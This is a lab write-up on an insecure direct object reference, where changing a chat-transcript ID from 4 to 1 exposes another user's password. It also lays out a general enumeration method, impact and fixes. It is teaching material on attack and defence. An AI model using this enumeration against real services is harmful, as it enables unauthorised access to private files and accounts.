## Lab Overview

**Vulnerability:** Insecure Direct Object References (IDOR)

**Category:** Horizontal Privilege Escalation / Broken Access Control

---

# Goal

Obtain **Carlos's password** and use it to solve the lab.

---

# Recon

While exploring the application, a **Live Chat** feature was discovered.

After finishing a chat session, the application provided a transcript download link.

Example:

```http
GET /download-transcript/4.txt
```

The transcript identifier (`4`) appeared to be a direct object reference.

---

# Testing

The transcript ID was modified.

Original request:

```http
GET /download-transcript/4.txt
```

Modified request:

```http
GET /download-transcript/1.txt
```

Instead of denying access, the application returned another user's chat transcript.

---

# Exploitation

The downloaded transcript contained sensitive information.

Example:

```text
You: Ok so my password is <carlos-password>.
```

The support agent confirmed the password:

```text
Hal Pline: Yes it is!
```

The disclosed password belonged to **Carlos**.

The credentials were then used to authenticate as Carlos and complete the lab.

---

# Root Cause

The application exposed chat transcripts using predictable identifiers.

It trusted the transcript ID supplied by the client and did not verify whether the authenticated user owned the requested transcript.

The server checked:

```text
Transcript ID Exists
```

But failed to check:

```text
Does this transcript belong to the current user?
```

---

# Vulnerability Flow

Normal behavior:

```text
User

↓

Download Own Transcript

↓

Transcript #4
```

Attack:

```text
Change Transcript ID

↓

Transcript #1

↓

Another User's Conversation

↓

Sensitive Information
```

---

# Why It Worked

The transcript filename acted as a direct object reference:

```text
4.txt
```

Changing the identifier allowed access to another user's file because the application performed no ownership validation.

This is a classic **Insecure Direct Object Reference (IDOR)** vulnerability.

---

# Testing Methodology

When testing file-based IDOR vulnerabilities:

1. Identify downloadable resources.
    

Examples:

```text
/download

/files

/uploads

/documents

/transcripts
```

2. Look for predictable identifiers.
    

Examples:

```text
1.txt

2.txt

3.pdf

100.jpg
```

3. Modify the identifier.
    

Example:

```http
GET /download-transcript/4.txt
```

↓

```http
GET /download-transcript/1.txt
```

4. Check whether another user's file is returned.
    

---

# Impact

An attacker may be able to:

- Read confidential files.
    
- Access private chat logs.
    
- Extract passwords or API keys.
    
- Download sensitive documents.
    
- Compromise user accounts.
    

---

# Prevention

- Enforce object-level authorization for every file request.
    
- Verify that the requested file belongs to the authenticated user.
    
- Avoid exposing predictable object identifiers.
    
- Store sensitive files outside publicly accessible locations.
    

---

# Key Takeaways

- File downloads are common targets for IDOR testing.
    
- Predictable file names or IDs should never be trusted.
    
- Every file request must include a server-side ownership check.
    
- Sensitive information inside accessible files can lead to full account compromise.